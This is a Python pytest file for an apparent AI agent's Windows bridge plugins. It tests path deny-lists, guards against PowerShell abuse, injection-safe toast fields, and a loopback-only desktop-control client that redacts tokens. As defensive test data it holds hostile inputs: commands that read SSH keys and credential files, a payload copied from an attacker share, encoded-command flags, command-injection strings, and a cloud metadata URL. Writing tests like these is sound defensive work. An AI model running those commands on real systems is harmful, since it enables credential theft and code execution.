"""Tests for Wave D D3: win_paths, win_bridge, and skydesk_bridge."""

from __future__ import annotations

import base64
import json
import time
from typing import Any

import httpx
import pytest

from verkt.aci.schemas import classify_tool_call
from verkt.domain.models import RiskTier
from verkt_plugins.skydesk_bridge import SkydeskClient, SkydeskError, validate_local_win_url
from verkt_plugins.win_bridge import build_win_bridge_plugin
from verkt_plugins.win_paths import (
    WinPathError,
    is_denied_win_path,
    normalize_win_path,
    scan_text_for_denied_win_paths,
)

# ---------------------------------------------------------------------------
# 1. win_paths adversarial bypass matrix
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "raw_path",
    [
        r"C:\Users\alice\AppData\Roaming\secret.txt",
        "c:/Users/alice/APPDATA/Local/foo",
        "/mnt/C/Users/alice/.SSH/id_rsa",
        r"\\?\C:\Users\alice\AppData\Local\Google\Chrome\User Data\Default\Cookies",
        r"C:\Work\..\Users\alice\AppData\foo",
        r"\\evil-host\share\file.txt",
        r"\\?\UNC\evil-host\share\file.txt",
        r"C:\Work\safe.txt:hidden_stream",
        r"C:\Work\..\..\escape.txt",
        r"C:\Users\alice\.aws\credentials",
        r"C:\Users\alice\.kube\config",
        r"C:\Windows\System32\config\SAM",
        r"C:\Users\alice\NTUSER.DAT",
        r"C:\Users\X\AppData.\Roaming",
        r"C:\Users\X\AppData \Roaming",
        r"C:\Users\X\.ssh.\id_rsa",
        r"C:\Users\X\ntuser.dat.",
        r"C:\Users\X\Google\Chrome.\User Data",
        r"C:\Users\X\...\safe.txt",
        "",
        "   ",
        "C:\\Work\\bad\x00file.txt",
        "C:\\Work\\bad\nfile.txt",
        "C:relative_no_slash.txt",
        "/etc/passwd",
    ],
)
def test_win_paths_denied_matrix(raw_path: str) -> None:
    assert is_denied_win_path(raw_path) is True


@pytest.mark.parametrize(
    ("raw_path", "expected_norm"),
    [
        (r"C:\Work\project\README.md", "c:/work/project/readme.md"),
        ("/mnt/c/Work/project/README.md", "c:/work/project/readme.md"),
        (r"\\?\D:\Data\.\sub\..\report.txt", "d:/data/report.txt"),
        ("/mnt/D", "d:/"),
    ],
)
def test_win_paths_allowed_and_normalized(raw_path: str, expected_norm: str) -> None:
    assert normalize_win_path(raw_path) == expected_norm
    assert is_denied_win_path(raw_path) is False


def test_win_paths_extra_deny_and_errors() -> None:
    assert is_denied_win_path(r"C:\Work\vault\keys.json", extra_deny=[r"C:\Work\vault"]) is True
    assert is_denied_win_path("/mnt/c/Work/vault/keys.json", extra_deny=["work/vault"]) is True
    assert is_denied_win_path(r"C:\Work\public\readme.md", extra_deny=[r"C:\Work\vault"]) is False
    with pytest.raises(WinPathError):
        normalize_win_path(r"\\evil\share\file.txt")
    with pytest.raises(WinPathError):
        normalize_win_path(r"C:\Work\file.txt:ads")
    with pytest.raises(WinPathError):
        normalize_win_path(r"C:\a\..\..\b")


def test_scan_text_for_denied_win_paths_and_redos() -> None:
    samples = [
        "Get-Content %APPDATA%\\secrets.txt",
        "Get-Content $env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State",
        "type $env:USERPROFILE\\.ssh\\id_rsa",
        r"Get-Content C:\Users\alice\AppData\Roaming\token.json",
        r"Get-Content C:\Users\X\AppData.\Roaming",
        r"Get-Content 'C:\Users\X\AppData \Roaming'",
        r"Get-Content C:\Users\X\.ssh.\id_rsa",
        r"Get-Content C:\Users\X\ntuser.dat.",
        r"Get-Content 'C:\Users\X\Google\Chrome.\User Data'",
        "cat /mnt/c/Users/alice/.ssh/id_rsa",
        r"Copy-Item \\evil-server\share\payload.ps1 C:\Temp\x.ps1",
    ]
    for s in samples:
        assert scan_text_for_denied_win_paths(s), f"expected denied hit for: {s}"

    assert scan_text_for_denied_win_paths(r"Get-Content C:\Work\project\README.md") == ()

    # LR-003 ReDoS guard: 50KB adversarial junk must scan in < 50ms
    junk = ("A" * 100 + ":\\" + "x" * 200 + " " + "\\\\" + "y" * 200 + " ") * 100
    t0 = time.monotonic()
    _ = scan_text_for_denied_win_paths(junk)
    assert (time.monotonic() - t0) < 0.05


# ---------------------------------------------------------------------------
# 2. win_bridge plugin catalog, RiskTier, RO vs Tier-3, security guards
# ---------------------------------------------------------------------------


def _make_recorder(response: tuple[int, str] = (0, "ok")) -> tuple[list[dict[str, Any]], Any]:
    calls: list[dict[str, Any]] = []

    async def _exec(
        argv: list[str], extra_env: dict[str, str] | None, timeout_sec: float, max_bytes: int,
    ) -> tuple[int, str]:
        calls.append({"argv": argv, "env": extra_env, "timeout_sec": timeout_sec, "max_bytes": max_bytes})
        return response

    return calls, _exec


def test_win_bridge_catalog_risk_tiers_and_classify() -> None:
    catalog, _ = build_win_bridge_plugin(
        allowed_apps={"notepad": r"C:\Windows\System32\notepad.exe"},
        allow_cdp=True,
        skydesk_url="http://127.0.0.1:18443",
    )
    by_name = {item["tool_name"]: item for item in catalog}

    ro_tools = [
        "win.processes",
        "win.disks",
        "win.windows",
        "win.sysinfo",
        "win.clipboard_read",
        "win.chrome_cdp_list",
        "win.skydesk_screenshot",
        "win.skydesk_ui_tree",
    ]
    tier3_tools = [
        "win.powershell",
        "win.launch_app",
        "win.toast",
        "win.chrome_cdp",
        "win.skydesk_click",
        "win.skydesk_type",
        "win.skydesk_hotkey",
    ]

    for name in ro_tools:
        assert by_name[name]["risk_tier"] == "RO"
        tier, _ = classify_tool_call(
            "call_plugin_tool",
            {"plugin_id": "win", "tool_name": name, "args": {}},
            "/tmp",
            plugin_catalog=catalog,
        )
        assert tier == RiskTier.RO

    for name in tier3_tools:
        assert by_name[name]["risk_tier"] == "TIER3_EXTERNAL"
        tier, _ = classify_tool_call(
            "call_plugin_tool",
            {"plugin_id": "win", "tool_name": name, "args": {}},
            "/tmp",
            plugin_catalog=catalog,
        )
        assert tier == RiskTier.TIER3_EXTERNAL


async def test_win_bridge_readonly_and_disabled() -> None:
    ro_cat, ro_inv = build_win_bridge_plugin(readonly=True)
    assert all(item["risk_tier"] == "RO" for item in ro_cat)
    rc, msg = await ro_inv("win", "win.powershell", {"script": "Write-Output 1"})
    assert rc != 0 and "unavailable" in msg.lower()

    dis_cat, dis_inv = build_win_bridge_plugin(enabled=False)
    assert dis_cat == []
    rc2, msg2 = await dis_inv("win", "win.processes", {})
    assert rc2 != 0 and "disabled" in msg2.lower()


async def test_win_clipboard_read_truncates_and_redacts() -> None:
    custom_secret = "SUPER_CUSTOM_SECRET_987654"
    secret_prefix = (
        "anthropic=sk-ant-1234567890abcdefghijklmnop "
        "github=ghp_1234567890abcdefghijklmnop "
        f"custom={custom_secret} \x00tail "
    )
    huge_clipboard = secret_prefix + ("Z" * 30_000)
    calls, rec = _make_recorder((0, huge_clipboard))
    _, inv = build_win_bridge_plugin(extra_secrets=[custom_secret], exec_fn=rec)

    rc, out = await inv("win", "win.clipboard_read", {})
    assert rc == 0
    assert out.startswith("[UNTRUSTED_DATA:win.clipboard_read]\n")
    body = out.split("\n", 1)[1]
    assert len(body.encode("utf-8")) <= 16_384
    assert "\x00" not in body
    assert "sk-ant-1234567890abcdefghijklmnop" not in body
    assert "ghp_1234567890abcdefghijklmnop" not in body
    assert custom_secret not in body
    assert "[REDACTED]" in body
    assert calls[0]["argv"][0] == "powershell.exe"


async def test_win_powershell_guards_and_strict_argv() -> None:
    calls, rec = _make_recorder((0, "ok output sk-ant-9999999999abcdefghijklmnop"))
    _, inv = build_win_bridge_plugin(exec_fn=rec)

    blocked_scripts = [
        "Get-Content %APPDATA%\\foo",
        "Get-Content $env:APPDATA\\foo",
        r"Get-Content C:\Users\a\AppData\Local\secret.txt",
        "powershell -EncodedCommand SQBFAFgA",
        "powershell -enc SQBFAFgA",
        "powershell -en SQBFAFgA",
        "powershell -e SQBFAFgA",
        "powershell -ec SQBFAFgA",
        "Write-Output 'hi\x00there'",
        "   ",
    ]
    for script in blocked_scripts:
        rc, _ = await inv("win", "win.powershell", {"script": script})
        assert rc != 0, f"expected blocked script: {script!r}"
    assert calls == []

    # Invalid timeouts fail closed
    for bad_t in (True, False, 0, -5, 999, float("nan"), float("inf")):
        rc, _ = await inv("win", "win.powershell", {"script": "Get-Date", "timeout_sec": bad_t})
        assert rc != 0

    rc, out = await inv("win", "win.powershell", {"script": "Get-Date", "timeout_sec": 12})
    assert rc == 0
    assert "sk-ant-9999999999abcdefghijklmnop" not in out
    assert "[REDACTED]" in out
    assert calls[0]["argv"] == [
        "powershell.exe",
        "-NoProfile",
        "-NonInteractive",
        "-ExecutionPolicy",
        "Bypass",
        "-Command",
        "Get-Date",
    ]
    assert calls[0]["timeout_sec"] == 12.0


async def test_win_launch_app_allowlist_and_guards() -> None:
    calls, rec = _make_recorder((0, "launched"))
    _, inv = build_win_bridge_plugin(
        allowed_apps={
            "notepad": r"C:\Windows\System32\notepad.exe",
            "bad_app": r"C:\Users\alice\AppData\Local\evil.exe",
        },
        exec_fn=rec,
    )

    rc, out = await inv("win", "win.launch_app", {"app_id": "notepad", "args": [r"C:\Work\notes.txt"]})
    assert rc == 0 and out == "launched"
    assert calls[0]["argv"] == [r"C:\Windows\System32\notepad.exe", r"C:\Work\notes.txt"]

    # Unregistered / arbitrary exe rejected
    rc2, _ = await inv("win", "win.launch_app", {"app_id": "calc.exe"})
    assert rc2 != 0
    # Denied exe path rejected
    rc3, _ = await inv("win", "win.launch_app", {"app_id": "bad_app"})
    assert rc3 != 0
    # Denied path in app args rejected
    rc4, _ = await inv("win", "win.launch_app", {"app_id": "notepad", "args": [r"C:\Users\a\AppData\secret.txt"]})
    assert rc4 != 0


async def test_win_toast_env_only_no_interpolation() -> None:
    calls, rec = _make_recorder((0, "shown"))
    _, inv = build_win_bridge_plugin(exec_fn=rec)

    evil_title = '"; calc.exe; "'
    evil_body = "<script>&$(Start-Process calc.exe)</script>"
    rc, _ = await inv("win", "win.toast", {"title": evil_title, "body": evil_body})
    assert rc == 0
    assert len(calls) == 1
    ps_script = calls[0]["argv"][-1]
    assert evil_title not in ps_script
    assert evil_body not in ps_script
    assert "$env:VERKT_TOAST_TITLE" in ps_script
    assert "$env:VERKT_TOAST_BODY" in ps_script
    assert calls[0]["env"] == {"VERKT_TOAST_TITLE": evil_title, "VERKT_TOAST_BODY": evil_body}


async def test_win_chrome_cdp_allowlist_and_mock_transport() -> None:
    def _handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/json/list":
            return httpx.Response(200, json=[{"id": "tab1", "title": "Example"}])
        if request.url.path == "/json/activate/tab1":
            return httpx.Response(200, text="Target activated")
        return httpx.Response(404, text="not found")

    transport = httpx.MockTransport(_handler)
    _, inv = build_win_bridge_plugin(allow_cdp=True, cdp_ports=(9222,), cdp_transport=transport)

    rc, out = await inv("win", "win.chrome_cdp_list", {"port": 9222})
    assert rc == 0 and "tab1" in out

    rc_bad_port, _ = await inv("win", "win.chrome_cdp_list", {"port": 9223})
    assert rc_bad_port != 0

    rc_bad_host, _ = await inv("win", "win.chrome_cdp_list", {"host": "169.254.169.254", "port": 9222})
    assert rc_bad_host != 0

    rc_act, out_act = await inv("win", "win.chrome_cdp", {"action": "activate", "port": 9222, "target_id": "tab1"})
    assert rc_act == 0 and "activated" in out_act


# ---------------------------------------------------------------------------
# 3. skydesk_bridge tests (host allowlist, RO/Tier-3, token redaction)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "bad_url",
    [
        "https://evil.example.com",
        "http://169.254.169.254/latest/meta-data/",
        "http://8.8.8.8:8080",
        "ftp://127.0.0.1:18443",
        "http://user:pass@127.0.0.1:18443",
        "http://127.0.0.1:18443/bad\x00",
        "",
    ],
)
def test_skydesk_rejects_disallowed_urls(bad_url: str) -> None:
    with pytest.raises(SkydeskError):
        validate_local_win_url(bad_url)
    with pytest.raises(SkydeskError):
        SkydeskClient(bad_url)


def test_skydesk_allows_loopback_and_wsl_rfc1918(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("VERKT_WIN_HOST_IP", "172.24.16.1")
    assert validate_local_win_url("http://127.0.0.1:18443") == "http://127.0.0.1:18443"
    assert validate_local_win_url("http://[::1]:18443") == "http://[::1]:18443"
    assert validate_local_win_url("http://localhost:18443") == "http://localhost:18443"
    assert validate_local_win_url("http://172.24.16.1:18443") == "http://172.24.16.1:18443"
    with pytest.raises(SkydeskError):
        validate_local_win_url("http://169.254.169.254:18443")


async def test_skydesk_ro_and_tier3_endpoints_and_redaction() -> None:
    token = "skydesk_secret_token_xyz98765"
    seen_auth: list[str | None] = []
    img_b64 = base64.b64encode(b"\x89PNG\r\n\x1a\n" + b"A" * 64).decode("ascii")

    def _handler(request: httpx.Request) -> httpx.Response:
        seen_auth.append(request.headers.get("authorization"))
        if request.url.path == "/v1/screenshot":
            return httpx.Response(200, json={"mime_type": "image/png", "data_b64": img_b64})
        if request.url.path == "/v1/ui_tree":
            return httpx.Response(200, json={"root": f"Window token={token}"})
        if request.url.path == "/v1/click":
            body = json.loads(request.content)
            return httpx.Response(200, json={"ok": True, "clicked": body})
        if request.url.path == "/v1/type":
            body = json.loads(request.content)
            return httpx.Response(200, json={"ok": True, "len": len(body["text"])})
        if request.url.path == "/v1/hotkey":
            body = json.loads(request.content)
            return httpx.Response(200, json={"ok": True, "keys": body["keys"]})
        return httpx.Response(404, text="not found")

    transport = httpx.MockTransport(_handler)
    async with SkydeskClient("http://127.0.0.1:18443", token=token, transport=transport) as cli:
        assert token not in repr(cli)
        assert token not in str(cli)

        shot = await cli.screenshot(max_bytes=4096)
        assert shot["byte_size"] == 72

        tree = await cli.ui_tree(max_chars=1024)
        assert token not in json.dumps(tree)
        assert "[REDACTED]" in json.dumps(tree)

        c_res = await cli.click(100, 200, button="left")
        assert c_res["clicked"] == {"x": 100, "y": 200, "button": "left"}

        t_res = await cli.type_text("hello")
        assert t_res["len"] == 5

        h_res = await cli.hotkey(["Ctrl", "C"])
        assert h_res["keys"] == ["Ctrl", "C"]

    assert all(h == f"Bearer {token}" for h in seen_auth)

    # End-to-end via win_bridge plugin + aclose() closes SkydeskClient transport
    transport_closed = 0

    class _TrackingTransport(httpx.MockTransport):
        async def aclose(self) -> None:
            nonlocal transport_closed
            transport_closed += 1
            await super().aclose()

    _, inv = build_win_bridge_plugin(
        skydesk_url="http://127.0.0.1:18443",
        skydesk_token=token,
        skydesk_transport=_TrackingTransport(_handler),
    )
    rc, out = await inv("win", "win.skydesk_screenshot", {"max_bytes": 4096})
    assert rc == 0 and '"byte_size":72' in out
    rc2, out2 = await inv("win", "win.skydesk_click", {"x": 10, "y": 20})
    assert rc2 == 0 and '"ok":true' in out2
    assert transport_closed == 0
    await inv.aclose()
    assert transport_closed == 1


async def test_skydesk_fail_closed_on_500_unreachable_and_redacts_token() -> None:
    token = "skydesk_super_secret_token_55555"

    def _err_500(request: httpx.Request) -> httpx.Response:
        return httpx.Response(500, text=f"internal error with Bearer {token} and raw {token}")

    async with SkydeskClient("http://127.0.0.1:18443", token=token, transport=httpx.MockTransport(_err_500)) as cli:
        with pytest.raises(SkydeskError) as exc_info:
            await cli.ui_tree()
        assert "500" in str(exc_info.value)
        assert token not in str(exc_info.value)

    def _unreachable(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError(f"connection refused token={token}")

    async with SkydeskClient(
        "http://127.0.0.1:18443", token=token, transport=httpx.MockTransport(_unreachable),
    ) as cli:
        with pytest.raises(SkydeskError) as exc_info2:
            await cli.screenshot()
        assert token not in str(exc_info2.value)
        assert "unreachable" in str(exc_info2.value)
